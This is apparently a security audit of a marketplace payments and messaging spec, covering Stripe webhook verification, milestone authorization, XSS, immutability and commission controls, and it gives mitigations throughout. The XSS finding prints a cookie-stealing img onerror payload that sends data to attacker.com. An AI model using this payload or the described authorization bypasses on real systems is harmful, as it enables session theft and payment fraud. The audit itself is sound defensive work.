# Phase 2 Security Audit — Elliot Findings
## Payments, Communication & Trust

**Scope:** Stripe webhook handling, milestone state transitions, payment authorization, messaging, RLS policies, commission calculation, refund flows.

**Method:** Dual-track analysis — builder intent vs. actual enforcement. Gaps identified where spec diverges from code or config.

---

## CRITICAL GAPS

### 1. Stripe Webhook Signature Verification Missing
**Builder view:** All webhooks from Stripe verified via signature.  
**Attacker view:** Spec shows `handleStripeWebhook(event)` at line 877 but NO signature verification code. The handler receives a `Stripe.Event` but the REQUEST HANDLER (not shown in spec) must call `stripe.webhooks.constructEvent(body, sig, secret)` to verify the signature header. Without this, any server sending a fake webhook can:
- Trigger `payment_intent.succeeded` on a fake milestone
- Mark a milestone `approved` without client action
- Create false transfers and claim payout

**Enforcement gap:** The handler assumes trusted input. If the caller doesn't verify the signature, the entire payment flow is spoofed.  
**Mitigation required:** Show signature verification in the request handler BEFORE calling `handleStripeWebhook`. Test with Stripe's test event signing keys.

---

### 2. Milestone Approval Not Authorized to Client
**Builder view:** Client approves → builder gets paid.  
**Attacker view:** `transition_milestone_status(p_milestone_id, p_new_status, p_actor_id)` at line 496 validates the state machine but NEVER checks if `p_actor_id` is the job's client. A builder could:
- Fetch their milestone ID
- Call `transition_milestone_status(milestone_id, 'approved', builder_id)`
- Skip past the approval state and trigger the transfer

**Enforcement gap:** The function has no authorization check. Line 513-524 validates transitions but not actor roles.  
**Mitigation required:** Before line 513, verify `p_actor_id` is the job's `client_id` for 'submitted' → 'approved'. Verify `p_actor_id` is the job's `builder_id` for 'funded' → 'submitted'.

---

### 3. Milestone Status Manipulation — No Actor Validation
**Builder view:** Only the builder can mark a milestone submitted. Only the client can approve.  
**Attacker view:** The state function doesn't validate WHO called it. A malicious user could:
- Call the function with a fake `p_actor_id` to bypass role checks
- Mark someone else's milestone approved/paid

**Enforcement gap:** `transition_milestone_status` treats `p_actor_id` as opaque. The function must validate against the job schema:
- For `submitted`, require `p_actor_id = builder_id` (from `jobs.hired_builder_id` → `builder_profiles.user_id`)
- For `approved`, require `p_actor_id = client_id` (from `jobs.client_id`)
- For `disputed`, allow both parties

**Mitigation required:** Join to `jobs` table inside the function. Validate actor role before applying transition.

---

### 4. Message Content Not Escaped (XSS Risk)
**Builder view:** Messages stored safely in database.  
**Attacker view:** `messages.content TEXT NOT NULL` at line 170 stores raw input. No sanitization or escaping mentioned. A malicious builder could send:
```
<img src=x onerror="fetch('https://attacker.com/steal?cookie=' + document.cookie)">
```
The client's browser renders this in the message thread. If the frontend doesn't escape, cookies and auth tokens leak. The RLS prevents unauthorized database access, but doesn't prevent XSS on authorized users.

**Enforcement gap:** No mention of escaping in the spec. The database is agnostic to XSS — the app layer must escape on render.  
**Mitigation required:** Document that the frontend MUST escape `messages.content` on render. Use a library like `DOMPurify` or React's built-in escaping. Alternatively, store a sanitized version in the database.

---

### 5. Message Immutability Not DB-Enforced
**Builder view:** Messages are immutable for dispute evidence.  
**Attacker view:** The spec says "No UPDATE or DELETE policies" at line 1145, but this is a POLICY, not a constraint. An admin or service role COULD:
- Execute `DELETE FROM messages WHERE id = xxx` via service role
- Or `UPDATE messages SET content = 'doctored content'`

The audit_log might not capture DDL changes either.

**Enforcement gap:** Immutability is a governance promise, not a database constraint.  
**Mitigation required:** Create a trigger that RAISES an exception on UPDATE or DELETE to messages. Or: use database-level role permissions to prevent service role from updating/deleting after insertion.

---

### 6. Commission Rate Not Shown as Read-Only
**Builder view:** Commission is fixed at payout time.  
**Attacker view:** Line 779 shows `commissionRate` variable but doesn't specify WHERE it comes from. If it's stored in the builder's profile or a config table that the builder can modify, they could:
- Lower the commission rate just before a transfer
- The spec stores `commission_rate_bps` in transactions (line 84), so it's recorded, but WHERE is it READ from?

**Enforcement gap:** The spec doesn't show the commission rate source or whether it's user-writable.  
**Mitigation required:** Show that `platform_commission_rate_bps` is stored in a `platform_config` table or environment variable, NOT in builder_profiles. Add a trigger that rejects any UPDATE to this field except via service role. Document that the rate is fixed at job creation or milestone creation time.

---

### 7. Payment Intent ID Not Unique (Claim Confusion)
**Builder view:** Each milestone's payment is tracked via `payment_intent_id`.  
**Attacker view:** The milestones table defines `payment_intent_id TEXT` at line 66 but there's NO `UNIQUE` constraint. A builder could:
- Update their milestone to point to another client's payment intent: `UPDATE milestones SET payment_intent_id = 'pi_rich_client' WHERE id = my_milestone`
- The transfer webhook handler would see a `payment_intent.succeeded` and the builder could intercept it

**Enforcement gap:** `payment_intent_id` is mutable and non-unique. After a payment succeeds and funds are held, the milestone's `payment_intent_id` should be immutable.  
**Mitigation required:** Add `UNIQUE(payment_intent_id) WHERE payment_intent_id IS NOT NULL` constraint. Add a trigger that prevents UPDATE to `payment_intent_id` after `status = 'funded'`.

---

### 8. Refund Loop Not Shown (Incomplete Spec)
**Builder view:** Refunds only via dispute or Stripe chargeback.  
**Attacker view:** The spec mentions `charge.refunded` webhook at line 852 but the handler code `handleChargeRefunded` is not shown. Without seeing the handler:
- Does it check if the charge matches an existing transaction?
- Does it prevent refunding the same charge twice?
- Does it update the milestone status correctly?

**Enforcement gap:** The refund pathway is incomplete. Could be robust, could be loopy.  
**Mitigation required:** Show the full `handleChargeRefunded` handler. Validate that it:
- Finds the transaction via `stripe_refund_id`
- Checks the refund amount against the original charge
- Sets transaction status to `refunded` idempotently
- Prevents double-refunds by checking for existing refund_id

---

### 9. Dispute Evidence Can Be Deleted (Service Role)
**Builder view:** Evidence is immutable once submitted.  
**Attacker view:** The RLS policy for `dispute_evidence` is not shown. If service role can delete evidence, an insider could erase evidence to favor one party. No audit trail of deletion is mentioned.

**Enforcement gap:** Evidence immutability relies on governance, not enforcement.  
**Mitigation required:** Create a `dispute_evidence_archive` table (append-only). Log all evidence submissions and deletions to audit_log with actor ID. Add a trigger that prevents DELETE on dispute_evidence.

---

### 10. Revision Count Enforced via Audit Log (Fragile)
**Builder view:** Max 2 revisions per milestone enforced.  
**Attacker view:** Line 531-539 counts revisions from the audit_log:
```sql
SELECT COUNT(*) INTO v_revision_count
FROM public.audit_log
WHERE target_type = 'milestone' AND target_id = p_milestone_id
  AND event_type = 'milestone.revision_requested';
```

If the audit_log itself is deletable or if events aren't logged, the count is wrong. Also, what if a builder requests revision, then a service role deletes the audit entry?

**Enforcement gap:** The enforcement is indirect (via audit_log). The audit_log's append-only property is not shown.  
**Mitigation required:** Make audit_log truly immutable (trigger on DELETE). Or: add a `revision_count` INTEGER column to milestones and increment it on each revision, trusting the trigger, not a query.

---

## SUMMARY

| Gap | Severity | Impact |
|-----|----------|--------|
| Webhook signature not verified | CRITICAL | Spoofed payments, fake transfers |
| Milestone approval not authorized | CRITICAL | Builder can approve own milestones |
| Milestone status no actor validation | CRITICAL | Any user can manipulate any milestone |
| Messages not XSS-escaped | HIGH | Data theft via XSS on authorized users |
| Message immutability (governance only) | MEDIUM | Insider can alter dispute evidence |
| Commission rate source not shown | MEDIUM | Builder might manipulate commission |
| Payment intent ID not unique | MEDIUM | Claim confusion, payout interception |
| Refund handler incomplete | MEDIUM | Unknown refund behavior |
| Dispute evidence deletable | MEDIUM | Evidence tampering by admin |
| Revision count via audit log | MEDIUM | Revision loop DoS possible |

**Next step:** Before Phase 2 implementation, show:
1. Stripe webhook request handler with signature verification
2. Authorization checks in `transition_milestone_status`
3. XSS escaping strategy (frontend or database)
4. Audit log immutability enforcement
5. Commission rate immutability
